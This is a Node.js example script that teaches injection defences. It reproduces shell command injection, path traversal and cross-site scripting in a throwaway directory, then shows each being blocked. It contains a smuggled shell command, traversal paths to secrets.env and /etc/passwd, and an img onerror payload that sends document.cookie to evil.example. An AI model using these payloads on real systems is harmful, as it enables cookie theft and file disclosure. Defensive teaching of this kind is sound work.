/**
 * Injection: untrusted input reaching a shell, the file system, or HTML.
 * Each attack below really runs, inside a throwaway directory, and is then stopped by the fix.
 *
 * Run: node examples/web/injection.mjs
 */

import assert from "node:assert/strict";
import { exec, execFile } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { isAbsolute, join, relative, resolve } from "node:path";
import { promisify } from "node:util";

const sandbox = mkdtempSync(join(tmpdir(), "injection-"));
process.on("exit", () => rmSync(sandbox, { recursive: true, force: true }));

// #region command
const input = "hello; touch pwned"; // e.g. a filename or message from a request

// exec() hands one string to /bin/sh, so `;` ends the echo and starts a new command.
await promisify(exec)(`echo ${input}`, { cwd: sandbox });
assert.ok(existsSync(join(sandbox, "pwned")), "the shell ran the attacker's command");
rmSync(join(sandbox, "pwned"));

// execFile() runs the program directly, with no shell. The input is one argument, nothing more.
const { stdout } = await promisify(execFile)("echo", [input], { cwd: sandbox });
assert.equal(stdout, "hello; touch pwned\n");
assert.ok(!existsSync(join(sandbox, "pwned")), "no shell, no injection");
// #endregion command

// #region path
const publicDir = join(sandbox, "public");
mkdirSync(publicDir);
writeFileSync(join(publicDir, "logo.txt"), "logo");
writeFileSync(join(sandbox, "secrets.env"), "DB_PASSWORD=hunter2");

// Naive: join the requested name onto the public folder.
const naive = (name) => readFileSync(join(publicDir, name), "utf8");
assert.equal(naive("logo.txt"), "logo");
assert.equal(naive("../secrets.env"), "DB_PASSWORD=hunter2", "`..` walks out of public/");

// Fix: resolve to an absolute path, then require it to still be inside the folder.
function resolveInside(baseDir, untrusted) {
  const target = resolve(baseDir, untrusted);
  const rel = relative(baseDir, target);
  if (rel === "" || rel.startsWith("..") || isAbsolute(rel)) {
    throw new Error(`path escapes ${baseDir}: ${untrusted}`);
  }
  return target;
}
assert.equal(readFileSync(resolveInside(publicDir, "logo.txt"), "utf8"), "logo");
for (const attack of ["../secrets.env", "a/../../secrets.env", "/etc/passwd", decodeURIComponent("..%2Fsecrets.env")]) {
  assert.throws(() => resolveInside(publicDir, attack), /escapes/, attack);
}
// #endregion path

// #region html
function escapeHtml(text) {
  return text
    .replaceAll("&", "&amp;") // first, or it would re-escape the others
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;")
    .replaceAll('"', "&quot;")
    .replaceAll("'", "&#39;");
}

const comment = `<img src=x onerror="fetch('//evil.example/?c='+document.cookie)">`;
assert.match(`<p>${comment}</p>`, /<img/, "spliced in, the comment becomes markup that runs");
assert.equal(
  `<p>${escapeHtml(comment)}</p>`,
  "<p>&lt;img src=x onerror=&quot;fetch(&#39;//evil.example/?c=&#39;+document.cookie)&quot;&gt;</p>",
);

// Escaping doesn't make a URL safe: `javascript:` URLs contain nothing to escape.
// For a user-supplied link, parse it and allow only the schemes you expect.
function safeHref(untrusted) {
  try {
    const url = new URL(untrusted);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : null;
  } catch {
    return null; // not an absolute URL at all
  }
}
assert.equal(safeHref("https://example.com/a?b=1"), "https://example.com/a?b=1");
assert.equal(safeHref("javascript:alert(document.cookie)"), null);
assert.equal(safeHref(" JaVaScRiPt:alert(1)"), null, "URL parsing normalises case and spaces");
assert.equal(safeHref("data:text/html,<script>alert(1)</script>"), null);
// #endregion html

console.log("injection: shell, path and HTML attacks all reproduced and blocked");
